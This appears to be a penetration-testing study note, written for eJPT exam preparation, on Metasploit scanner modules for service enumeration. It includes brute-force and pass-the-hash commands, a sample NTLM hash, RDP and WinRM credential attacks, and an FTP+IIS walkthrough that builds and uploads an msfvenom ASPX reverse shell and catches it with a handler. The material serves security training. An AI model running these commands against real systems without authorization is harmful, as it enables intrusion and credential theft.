# Metasploit — Enumeration & Scanning

Related: [[0.8 lateral_movement]]

Metasploit's auxiliary scanner modules for enumerating services. This is the **msfconsole route** — for the standalone-tool equivalents (enum4linux, snmpwalk, smbclient etc.) see [[enumeration]].

> **When to use MSF over standalone tools:** when you want results stored in the database and queryable across many hosts (`db_nmap` → `hosts -R` → run a scanner against everything at once). For a single service on a single host, the standalone tool is usually faster. See [[metasploit]] for the full database/workspace workflow.

---

## The Auxiliary Scanner Pattern

Every scanner module works the same way:

```bash
use auxiliary/scanner/<service>/<module>
set RHOSTS <target>          # or a range: 10.10.10.0/24, or hosts -R from the DB
show options                 # check what else is required
run
```

- **`run`** and **`exploit`** are interchangeable for auxiliary modules (most people use `run`)
- **`set THREADS 10`** speeds up scanning across a range
- Findings are auto-saved to the database — check with `creds`, `vulns`, `services`

---

## Database-Driven Workflow (the real strength)

```bash
# 0. Before starting msfconsole
service postgresql start      # start the DB server
msfdb init                    # first run only: create + connect MSF's database

# (then launch msfconsole)
db_status                     # verify: "connected to msf"

# Optional but recommended: isolate this engagement
workspace -a lab1             # create + switch to a workspace

# 1. Scan into the database
db_nmap -sC -sV -p- <target>
#    ^ can't scan through a pivot — use scanner/portscan/tcp for routed nets

# 2. See what was found
services
hosts

# 3. Load a scanner, populate RHOSTS from the DB automatically
use auxiliary/scanner/smb/smb_version
services -S smb -R            # sets RHOSTS to every host running SMB
run

# 4. Review what scanners recorded
creds                         # any credentials found
vulns                         # any vulnerabilities flagged
```

See [[metasploit]] for full database setup and workspace management.

---

## Brute-forceable Services (quick index)

Most services with authentication have a `*_login` module — the pattern is almost always `auxiliary/scanner/<service>/<service>_login`.

|Service|Port|Module|
|---|---|---|
|FTP|21|`scanner/ftp/ftp_login`|
|SSH|22|`scanner/ssh/ssh_login`|
|Telnet|23|`scanner/telnet/telnet_login`|
|SMTP|25|`scanner/smtp/smtp_enum` (user enum, not true brute)|
|POP3|110|`scanner/pop3/pop3_login`|
|IMAP|143|`scanner/imap/imap_login`|
|SMB|139/445|`scanner/smb/smb_login`|
|SNMP|161/udp|`scanner/snmp/snmp_login` (community strings)|
|LDAP|389|`scanner/ldap/ldap_login`|
|HTTP Basic auth|80/443|`scanner/http/http_login` (Basic auth only, not forms)|
|MySQL|3306|`scanner/mysql/mysql_login`|
|MSSQL|1433|`scanner/mssql/mssql_login`|
|PostgreSQL|5432|`scanner/postgres/postgres_login`|
|MongoDB|27017|`scanner/mongodb/mongodb_login`|
|Redis|6379|`scanner/redis/redis_login`|
|VNC|5900|`scanner/vnc/vnc_login`|
|WinRM|5985|`scanner/winrm/winrm_login`|
|RDP|3389|No MSF brute module — use [[hydra]] or `nxc rdp` ([[netexec]]) (see RDP section)|

**Two things that apply to every login module:**

- `ssh_login` and `smb_login` are special — on success they **open a session / store creds automatically**, not just print a `[+]`.
- After any successful brute, set `DB_ALL_CREDS true` on the next login module to auto-spray every credential you've found against other services. That's the credential-reuse loop, automated.
- **Ports are defaults only** — a service can run on any port. Trust your `services` output over this table when they disagree.

---

## SMB (Port 445 / 139)

```bash
# Version / OS detection
use auxiliary/scanner/smb/smb_version
set RHOSTS <target>
run

# Enumerate shares
use auxiliary/scanner/smb/smb_enumshares
set RHOSTS <target>
run

# Enumerate users
use auxiliary/scanner/smb/smb_enumusers
set RHOSTS <target>
run

# Check for EternalBlue (MS17-010)
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <target>
run

# Brute force / credential testing with a password list
use auxiliary/scanner/smb/smb_login
set RHOSTS <target>
set SMBUser administrator
set PASS_FILE /usr/share/wordlists/rockyou.txt
run

# Pass-the-hash — use NTLM hashes directly instead of passwords
# Hash format in PASS_FILE must be full LM:NTLM or just NTLM:
# aad3b435b51404eeaad3b435b51404ee:e9e1ad2a405a6dd5d320d37f5d60c5e7
use auxiliary/scanner/smb/smb_login
set RHOSTS <target>
set SMBUser nancy
set PASS_FILE /root/leaked-hashes.txt   # file containing LM:NTLM hashes
run
# [+] with (Pwn3d!) = admin rights → use psexec/wmiexec for a shell
# [+] without (Pwn3d!) = valid auth but not admin → can read shares, not exec
```

> **Reading smb_login output:** `[+]` = authenticated successfully. `(Pwn3d!)` after `[+]` = the account has local admin rights (can run psexec, access C$, ADMIN$). Without `(Pwn3d!)` the account is valid but low-privilege — use it to browse accessible shares, not to get a shell via psexec.

> **Reading smb_enumshares output:** `IPC$` and `print$` are default admin shares present on almost every SMB server — finding only those means no custom shares are exposed. The `[-] SMB1 negotiate` line is harmless: the module probes port 139 (SMB1), gets refused by a modern server, and falls back to 445 (SMB3).

Standalone equivalents: `enum4linux -a`, `smbclient -L`, `smbmap` — see [[enumeration]].

---

## FTP (Port 21)

```bash
# Version detection
use auxiliary/scanner/ftp/ftp_version
set RHOSTS <target>
run

# Check for anonymous login
use auxiliary/scanner/ftp/anonymous
set RHOSTS <target>
run

# Brute force
use auxiliary/scanner/ftp/ftp_login
set RHOSTS <target>
set USER_FILE users.txt
set PASS_FILE /usr/share/wordlists/rockyou.txt
run
```

> **No FTP user-enum module exists** — standard FTP returns the same error for valid and invalid users. Pull real usernames from a shell you already have (`cat /etc/passwd`) or from the web app, then feed them to `ftp_login` as `USER_FILE`.

### FTP + IIS — Upload Shell via FTP

When FTP and IIS run on the same Windows host, the FTP root often maps directly to the IIS web root (`C:\inetpub\wwwroot`). This turns FTP write access into remote code execution:

```bash
# 1. Confirm IIS alongside FTP (look for iisstart.htm in FTP listing)
ftp <target>
ftp> ls                       # iisstart.htm / iis-85.png = IIS web root confirmed

# 2. Generate an ASPX reverse shell (IIS = Windows = ASPX, NOT php)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx

# 3. Upload via FTP
ftp> put shell.aspx

# 4. Set up handler
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <ip>
set LPORT 4444
run -j

# 5. Trigger by browsing to the shell
# curl http://<target>/shell.aspx
# or open in browser
```

> **IIS = ASPX, not PHP.** PHP won't execute on IIS. Use `-f aspx` in msfvenom ([[metasploit_msfvenom]]). The shell lands in the web root so it's accessible at `http://target/shell.aspx` directly.

---

## SSH (Port 22)

```bash
# Version detection
use auxiliary/scanner/ssh/ssh_version
set RHOSTS <target>
run

# Enumerate valid users (timing-based; defeated by patched OpenSSH)
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS <target>
set USER_FILE users.txt
run

# Brute force — creates a session on success
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <target>
set USERNAME <user>
set PASS_FILE /usr/share/wordlists/rockyou.txt
run
# On success → sessions -i <id>

# Test a private key you found
use auxiliary/scanner/ssh/ssh_login_pubkey
set RHOSTS <target>
set USERNAME <user>
set KEY_PATH /path/to/id_rsa
run
```

---

## RDP (Port 3389)

Metasploit has **no RDP brute-force module** — use standalone tools for that. MSF covers detection and exploit checking only.

```bash
# Detect RDP (confirm it's actually RDP, useful for non-standard ports)
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS <target>
set RPORT 3389               # change if on a non-standard port
run

# BlueKeep vulnerability check (CVE-2019-0708) — safe, non-destructive
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS <target>
run
# "The target is vulnerable" → use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
```

**RDP brute force — use standalone tools:**

```bash
# hydra
hydra -L users.txt -P passwords.txt rdp://<target>
hydra -l administrator -P /usr/share/wordlists/rockyou.txt rdp://<target>

# crackmapexec (also validates creds and shows if account can RDP)
crackmapexec rdp <target> -u administrator -p password
crackmapexec rdp <target> -u users.txt -p passwords.txt
```

**Connecting once you have creds:**

```bash
xfreerdp /u:<user> /p:<password> /v:<target>
xfreerdp /u:<user> /p:<password> /v:<target> /cert:ignore /sec:rdp   # bypass NLA/cert errors
```

> **Common xfreerdp "connection reset" causes:** user not in Remote Desktop Users group; NLA enforced and something blocking; RDP restricted by IP. If RDP keeps failing despite valid creds, try WinRM (`evil-winrm`) or SMB (`psexec/wmiexec`) instead — they use the same Windows credentials and are often more reliable for lab boxes.

---

## WinRM (Port 5985 / 5986)

Windows Remote Management — PowerShell remoting. Often open on Windows servers alongside SMB. If it's open and you have creds, `evil-winrm` gives the cleanest shell.

```bash
# Check if WinRM is open and accepting connections
use auxiliary/scanner/winrm/winrm_auth_methods
set RHOSTS <target>
run

# Brute force WinRM credentials
use auxiliary/scanner/winrm/winrm_login
set RHOSTS <target>
set USERNAME administrator
set PASS_FILE /usr/share/wordlists/rockyou.txt
run
# [+] = valid creds → connect with evil-winrm

# Run a command via WinRM (no interactive shell)
use auxiliary/scanner/winrm/winrm_cmd
set RHOSTS <target>
set USERNAME <user>
set PASSWORD <pass>
set CMD whoami
run
```

**Connecting once you have creds — evil-winrm is the standard:**

```bash
evil-winrm -i <target> -u <user> -p <password>
evil-winrm -i <target> -u <user> -H <NTLM_hash>     # pass-the-hash
```

> **Port 5985 refused = WinRM disabled or not installed.** Port 5986 is the HTTPS variant — try that if 5985 is closed. WinRM must be explicitly enabled on Windows; it's on by default on Server editions but often off on workstations.

---

## SNMP (Port 161 / UDP)

```bash
# Enumerate everything with a community string
use auxiliary/scanner/snmp/snmp_enum
set RHOSTS <target>
set COMMUNITY public
run

# Brute force community strings
use auxiliary/scanner/snmp/snmp_login
set RHOSTS <target>
run
```

Standalone equivalents: `snmpwalk -v2c -c public`, `onesixtyone`, `snmp-check` — see [[enumeration]].

---

## SMTP (Port 25)

```bash
# Enumerate valid users
use auxiliary/scanner/smtp/smtp_enum
set RHOSTS <target>
set USER_FILE /usr/share/seclists/Usernames/top-usernames-shortlist.txt
run

# Version / banner
use auxiliary/scanner/smtp/smtp_version
set RHOSTS <target>
run
```

---

## DCERPC / NetBIOS (Port 135 / 139)

```bash
# Enumerate endpoints
use auxiliary/scanner/dcerpc/endpoint_mapper
set RHOSTS <target>
run

# NetBIOS name lookup
use auxiliary/scanner/netbios/nbname
set RHOSTS <target>/24
run
```

---

## Databases

```bash
# MySQL
use auxiliary/scanner/mysql/mysql_version
use auxiliary/scanner/mysql/mysql_login
use auxiliary/admin/mysql/mysql_enum             # enumerate (needs creds)

# MSSQL
use auxiliary/scanner/mssql/mssql_ping           # find MSSQL instances
use auxiliary/scanner/mssql/mssql_login

# Redis
use auxiliary/scanner/redis/redis_server         # info + unauth check

# MongoDB
use auxiliary/scanner/mongodb/mongodb_login
```

Set `RHOSTS` and `run` for each. For login modules add `USER_FILE` / `PASS_FILE`.

---

## HTTP / Web (Port 80 / 443)

Work top-to-bottom: fingerprint → discover → misconfiguration → auth. Identifying the **app/CMS** is the highest-value step — it's what turns "a web server exists" into a specific exploit.

### 1. Fingerprint

```bash
# Server banner + powered-by (Apache/nginx/IIS, PHP version, etc.)
use auxiliary/scanner/http/http_version
set RHOSTS <target>
run

# Full response headers — tech stack, security headers, cookies
use auxiliary/scanner/http/http_header
set RHOSTS <target>
run

# robots.txt — cheap info leak; often lists hidden/admin paths
use auxiliary/scanner/http/robots_txt
set RHOSTS <target>
run

# Page title — often names the CMS/app directly
use auxiliary/scanner/http/title
set RHOSTS <target>
run
```

### 2. Discover — directories and files

```bash
# Directory scan using a wordlist (standard first pass)
use auxiliary/scanner/http/dir_scanner
set RHOSTS <target>
run

# Brute-force directory names by generating them (no wordlist)
use auxiliary/scanner/http/brute_dirs
set RHOSTS <target>
run

# Look for interesting/known files (backups, configs, etc.)
use auxiliary/scanner/http/files_dir
set RHOSTS <target>
run

# Check whether directory listing is enabled
use auxiliary/scanner/http/dir_listing
set RHOSTS <target>
set PATH /somedir/
run
```

### 3. WordPress

When the app is WordPress, use the dedicated scanner — it finds plugins, themes, users, and version info in one pass:

```bash
use auxiliary/scanner/http/wordpress_scanner
set RHOSTS <target>
run
# [+] Detected Wordpress X.X
# [+] Detected plugin: <name> version <X.X.X>   ← this is your exploit target

# Once you have a plugin name and version, search for an exploit:
search <plugin_name>
# e.g. search duplicator → auxiliary/scanner/http/wordpress_duplicator_file_read
```

> **wordpress_scanner uses passive detection by default** — it reads the homepage source and may miss plugins that don't advertise themselves there (like Duplicator). If it finds nothing, switch to wpscan with aggressive detection:
> 
> ```bash
> wpscan --url http://<target> --enumerate ap --plugins-detection aggressive
> ```

### 4. Misconfiguration — dangerous methods

```bash
# Is HTTP PUT enabled? If so you may be able to upload a webshell directly
use auxiliary/scanner/http/http_put
set RHOSTS <target>
set PATH /uploads/
set FILENAME test.txt
set FILEDATA "test"
run
# If it works, PUT a .php payload to the same path, then browse to it
```

### 5. Authentication brute force

```bash
# HTTP BASIC auth only (browser 401 popup, NOT a login form)
use auxiliary/scanner/http/http_login
set RHOSTS <target>
set AUTH_URI /protected/
set USER_FILE users.txt
set PASS_FILE /usr/share/wordlists/rockyou.txt
set STOP_ON_SUCCESS true
run
```

> `http_login` only works on **HTTP Basic auth**. For a normal login form, use a CMS-specific module (e.g. `wordpress_login_enum`) or `hydra http-post-form`.

### 6. User enumeration

```bash
# Enumerate system users via Apache mod_userdir (~username)
use auxiliary/scanner/http/apache_userdir_enum
set RHOSTS <target>
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

### Finding server-specific modules

```bash
search type:auxiliary name:apache
search type:auxiliary name:tomcat
search type:auxiliary name:wordpress
search type:exploit name:<cms-or-app-name>
# e.g.:  search flatcore  /  search rejetto  /  search duplicator
```

Standalone equivalents (usually preferred for web): `gobuster`, `ffuf`, `nikto`, `whatweb`, `wpscan` — see [[web_enumeration]].

---

## Port Scanning (when db_nmap isn't available)

```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS <target>
set PORTS 21,22,25,80,139,445,3306,3389,5985
set THREADS 10
run
```

> `db_nmap` is almost always better — faster and stores richer data. Use this module only when nmap isn't available **or when scanning through a pivot** — `db_nmap` can't reach routed networks but this module can (it obeys autoroute). See [[08-PIVOTING]].

---

## eJPT Tips

- **`db_nmap` + `services -S <name> -R`** is the killer workflow — scan once, fire scanners at every host running a given service without retyping IPs.
- **Login modules create sessions / store creds** — `ssh_login` and `smb_login` drop successful credentials into `creds` and (for SSH) open a session automatically.
- **smb_login with a hash file** — set `PASS_FILE` to a file of `LM:NTLM` hashes to spray them all. `(Pwn3d!)` in output = admin rights = psexec works.
- **`set THREADS 10`** for range scans — much faster than default.
- **Check `creds` and `vulns` after every scanner** — findings are recorded automatically.
- **For web: fingerprint → discover → wordpress_scanner if WordPress → search the plugin name.** The plugin version is usually the exploit target, not the WordPress version itself.
- **FTP + IIS = ASPX shell** — if FTP write access maps to the IIS web root, upload a `.aspx` payload (not `.php`) and browse to it. This is a common Windows lab foothold.
- **RDP brute = hydra or crackmapexec, not MSF** — MSF has no RDP login module. If RDP keeps failing despite valid creds, the user probably isn't in Remote Desktop Users group — try WinRM or SMB exec instead.
- **WinRM (5985) = evil-winrm** — if open and you have creds, `evil-winrm -i target -u user -p pass` gives the cleanest PowerShell shell. Also accepts `-H NTLM_hash` for pass-the-hash.
- **Prefer standalone tools for single hosts** — `enum4linux`, `snmpwalk`, `smbclient` are faster when you're not scanning a whole subnet.
- **`search type:auxiliary <service>`** finds any scanner module you don't have memorised.